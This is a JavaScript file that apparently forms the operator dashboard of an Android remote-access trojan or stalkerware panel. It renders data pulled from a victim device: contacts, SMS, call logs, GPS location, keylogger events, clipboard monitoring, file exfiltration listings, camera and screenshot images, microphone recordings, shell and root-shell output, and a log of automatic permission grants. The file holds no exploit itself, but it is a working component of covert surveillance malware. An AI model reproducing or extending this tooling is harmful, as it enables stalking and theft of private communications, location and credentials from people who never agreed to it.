(function () {
  "use strict";

  function esc(s) {
    return String(s == null ? "" : s)
      .replace(/&/g, "&amp;").replace(/</g, "&lt;")
      .replace(/>/g, "&gt;").replace(/"/g, "&quot;");
  }

  function table(obj) {
    var t = document.createElement("table");
    t.className = "tbl";
    Object.keys(obj).forEach(function (k) {
      if (typeof obj[k] === "object") return;
      var tr = document.createElement("tr");
      var th = document.createElement("th");
      th.textContent = k;
      var td = document.createElement("td");
      td.textContent = String(obj[k]);
      tr.appendChild(th);
      tr.appendChild(td);
      t.appendChild(tr);
    });
    return t;
  }

  function kvTable(rows, headers) {
    var t = document.createElement("table");
    t.className = "tbl";
    var thead = document.createElement("thead");
    var trh = document.createElement("tr");
    headers.forEach(function (h) {
      var th = document.createElement("th");
      th.textContent = h;
      trh.appendChild(th);
    });
    thead.appendChild(trh);
    t.appendChild(thead);
    var tb = document.createElement("tbody");
    rows.forEach(function (r) {
      var tr = document.createElement("tr");
      r.forEach(function (c) {
        var td = document.createElement("td");
        td.textContent = String(c == null ? "" : c);
        tr.appendChild(td);
      });
      tb.appendChild(tr);
    });
    t.appendChild(tb);
    return t;
  }

  var Renderers = {};

  Renderers.generic = function (args, result) {
    var pre = document.createElement("pre");
    pre.textContent = typeof result === "string" ? result
      : JSON.stringify(result, null, 2);
    return pre;
  };

  Renderers.device_info = function (args, r) {
    if (!r || r.status !== "ok") return Renderers.generic(args, r);
    var wrap = document.createElement("div");
    var grid = document.createElement("div");
    grid.className = "kv-grid";
    ["manufacturer", "model", "brand", "device", "product",
     "hardware", "sdk", "release", "fingerprint", "android_id"
    ].forEach(function (k) {
      if (r[k] == null) return;
      var cell = document.createElement("div");
      cell.className = "kv-cell";
      cell.innerHTML = '<span class="kv-k">' + esc(k) + '</span>' +
                       '<span class="kv-v">' + esc(r[k]) + '</span>';
      grid.appendChild(cell);
    });
    wrap.appendChild(grid);
    if (r.ip_addresses && r.ip_addresses.length) {
      var iplist = document.createElement("div");
      iplist.className = "hint";
      iplist.textContent = "IPs: " + r.ip_addresses.join(", ");
      wrap.appendChild(iplist);
    }
    return wrap;
  };

  Renderers.contacts = function (args, r) {
    if (!r || r.status !== "ok" || !r.contacts) return Renderers.generic(args, r);
    var rows = r.contacts.map(function (c) { return [c.name, c.number]; });
    var wrap = document.createElement("div");
    var count = document.createElement("div");
    count.className = "hint";
    count.textContent = r.count + " contacts";
    wrap.appendChild(count);
    wrap.appendChild(kvTable(rows, ["Name", "Number"]));
    return wrap;
  };

  Renderers.sms = function (args, r) {
    if (!r || r.status !== "ok" || !r.messages) return Renderers.generic(args, r);
    var wrap = document.createElement("div");
    var count = document.createElement("div");
    count.className = "hint";
    count.textContent = r.count + " messages";
    wrap.appendChild(count);
    var list = document.createElement("div");
    list.className = "sms-list";
    r.messages.forEach(function (m) {
      var item = document.createElement("div");
      item.className = "sms-item";
      var ts = m.date ? new Date(m.date).toLocaleString() : "";
      item.innerHTML = '<div class="sms-head"><span class="sms-from">' +
        esc(m.address) + '</span><span class="sms-ts">' + esc(ts) + '</span></div>' +
        '<div class="sms-body">' + esc(m.body) + '</div>';
      list.appendChild(item);
    });
    wrap.appendChild(list);
    return wrap;
  };

  Renderers.calllog = function (args, r) {
    if (!r || r.status !== "ok" || !r.calls) return Renderers.generic(args, r);
    var typeName = { 1: "Incoming", 2: "Outgoing", 3: "Missed", 4: "Voicemail", 5: "Rejected", 6: "Blocked" };
    var rows = r.calls.map(function (c) {
      return [c.number, typeName[c.type] || c.type,
              new Date(c.date).toLocaleString(), c.duration + "s"];
    });
    var wrap = document.createElement("div");
    var count = document.createElement("div");
    count.className = "hint";
    count.textContent = r.count + " calls";
    wrap.appendChild(count);
    wrap.appendChild(kvTable(rows, ["Number", "Type", "Time", "Duration"]));
    return wrap;
  };

  Renderers.location = function (args, r) {
    if (!r || r.status !== "ok") return Renderers.generic(args, r);
    var wrap = document.createElement("div");
    wrap.innerHTML = '<div class="kv-grid">' +
      '<div class="kv-cell"><span class="kv-k">Latitude</span><span class="kv-v">' + esc(r.lat) + '</span></div>' +
      '<div class="kv-cell"><span class="kv-k">Longitude</span><span class="kv-v">' + esc(r.lon) + '</span></div>' +
      '<div class="kv-cell"><span class="kv-k">Accuracy</span><span class="kv-v">' + esc(r.acc) + ' m</span></div>' +
      '<div class="kv-cell"><span class="kv-k">Provider</span><span class="kv-v">' + esc(r.provider) + '</span></div>' +
      '</div>';
    if (typeof r.lat === "number" && typeof r.lon === "number") {
      var a = document.createElement("a");
      a.href = "https://www.openstreetmap.org/?mlat=" + r.lat + "&mlon=" + r.lon + "#map=17/" + r.lat + "/" + r.lon;
      a.target = "_blank";
      a.textContent = "View on map";
      a.style.display = "inline-block";
      a.style.marginTop = "8px";
      wrap.appendChild(a);
    }
    return wrap;
  };

  Renderers.apps = function (args, r) {
    if (!r || r.status !== "ok" || !r.apps) return Renderers.generic(args, r);
    var rows = r.apps.map(function (a) {
      return [a.package, a.label, a.system ? "system" : "user", a.uid];
    });
    var wrap = document.createElement("div");
    var count = document.createElement("div");
    count.className = "hint";
    count.textContent = r.count + " apps";
    wrap.appendChild(count);
    wrap.appendChild(kvTable(rows, ["Package", "Label", "Kind", "UID"]));
    return wrap;
  };

  Renderers.wifi_scan = function (args, r) {
    if (!r || r.status !== "ok" || !r.networks) return Renderers.generic(args, r);
    var rows = r.networks.map(function (n) {
      return [n.ssid || "(hidden)", n.bssid, n.level + " dBm", n.frequency + " MHz"];
    });
    var wrap = document.createElement("div");
    var count = document.createElement("div");
    count.className = "hint";
    count.textContent = r.networks.length + " networks";
    wrap.appendChild(count);
    wrap.appendChild(kvTable(rows, ["SSID", "BSSID", "Signal", "Frequency"]));
    return wrap;
  };

  Renderers.network = function (args, r) {
    if (!r || r.status !== "ok") return Renderers.generic(args, r);
    return table(r);
  };

  Renderers.clipboard = function (args, r) {
    if (!r || r.status !== "ok") return Renderers.generic(args, r);
    var pre = document.createElement("pre");
    pre.textContent = r.text || "(empty)";
    return pre;
  };

  Renderers.keylog = function (args, r) {
    if (!r || r.status !== "ok" || !r.events) return Renderers.generic(args, r);
    var wrap = document.createElement("div");
    var count = document.createElement("div");
    count.className = "hint";
    count.textContent = r.count + " events";
    wrap.appendChild(count);
    var list = document.createElement("div");
    list.className = "keylog-list";
    r.events.forEach(function (e) {
      var item = document.createElement("div");
      item.className = "keylog-item";
      item.innerHTML = '<span class="keylog-pkg">' + esc(e.package) + '</span> ' +
        '<span class="keylog-text">' + esc(e.text) + '</span>';
      list.appendChild(item);
    });
    wrap.appendChild(list);
    return wrap;
  };

  Renderers.shell = function (args, r) {
    if (!r || r.status !== "ok") return Renderers.generic(args, r);
    var wrap = document.createElement("div");
    var meta = document.createElement("div");
    meta.className = "hint";
    meta.textContent = "exit=" + r.exit + " method=" + (r.method || "sh");
    wrap.appendChild(meta);
    var pre = document.createElement("pre");
    pre.textContent = r.output || "";
    wrap.appendChild(pre);
    return wrap;
  };

  Renderers.root_shell = Renderers.shell;
  Renderers.uid2000_helper = Renderers.generic;

  Renderers.file = function (args, r) {
    if (!r || r.status !== "ok") return Renderers.generic(args, r);

    if (r.entries) {
      var wrap = document.createElement("div");
      var count = document.createElement("div");
      count.className = "hint";
      count.textContent = r.entries.length + " entries";
      wrap.appendChild(count);
      var rows = r.entries.map(function (e) {
        return [e.is_dir ? "[DIR]" : "", e.name, e.size, new Date(e.mtime).toLocaleString()];
      });
      wrap.appendChild(kvTable(rows, ["", "Name", "Size", "Modified"]));
      return wrap;
    }

    if (r.data) {
      var wrap2 = document.createElement("div");
      var meta = document.createElement("div");
      meta.className = "hint";
      meta.textContent = "size=" + r.size + (r.truncated ? " (truncated)" : "");
      wrap2.appendChild(meta);
      var pre = document.createElement("pre");
      pre.textContent = atob(r.data).substring(0, 4000);
      wrap2.appendChild(pre);
      return wrap2;
    }

    return Renderers.generic(args, r);
  };

  Renderers.file_exfil = function (args, r) {
    if (!r || r.status !== "ok" || !r.files) return Renderers.generic(args, r);
    var rows = r.files.slice(0, 200).map(function (f) {
      return [f.path, f.size, new Date(f.mtime).toLocaleString()];
    });
    var wrap = document.createElement("div");
    var count = document.createElement("div");
    count.className = "hint";
    count.textContent = r.files.length + " files, " + r.total_bytes + " bytes total";
    wrap.appendChild(count);
    wrap.appendChild(kvTable(rows, ["Path", "Size", "Modified"]));
    return wrap;
  };

  Renderers.camera = function (args, r) {
    if (!r || r.status !== "ok" || !r.data) return Renderers.generic(args, r);
    var img = document.createElement("img");
    img.src = "data:image/jpeg;base64," + r.data;
    img.style.maxWidth = "100%";
    img.style.borderRadius = "6px";
    return img;
  };

  Renderers.screenshot = Renderers.camera;

  Renderers.mic = function (args, r) {
    if (!r || r.status !== "ok" || !r.data) return Renderers.generic(args, r);
    var audio = document.createElement("audio");
    audio.controls = true;
    audio.src = "data:audio/mp4;base64," + r.data;
    return audio;
  };

  Renderers.auto_grant_log = function (args, r) {
    if (!r || !r.logs) return Renderers.generic(args, r);
    var rows = r.logs.slice(0, 100).map(function (l) {
      return [new Date(l.timestamp).toLocaleTimeString(), l.action, l.label, l.confidence];
    });
    return kvTable(rows, ["Time", "Action", "Label", "Confidence"]);
  };

  Renderers.clipboard_watch = function (args, r) {
    if (!r || !r.entries) return Renderers.generic(args, r);
    var rows = r.entries.map(function (e) {
      return [new Date(e.ts).toLocaleTimeString(), e.text];
    });
    return kvTable(rows, ["Time", "Text"]);
  };

  window.Renderers = Renderers;
})();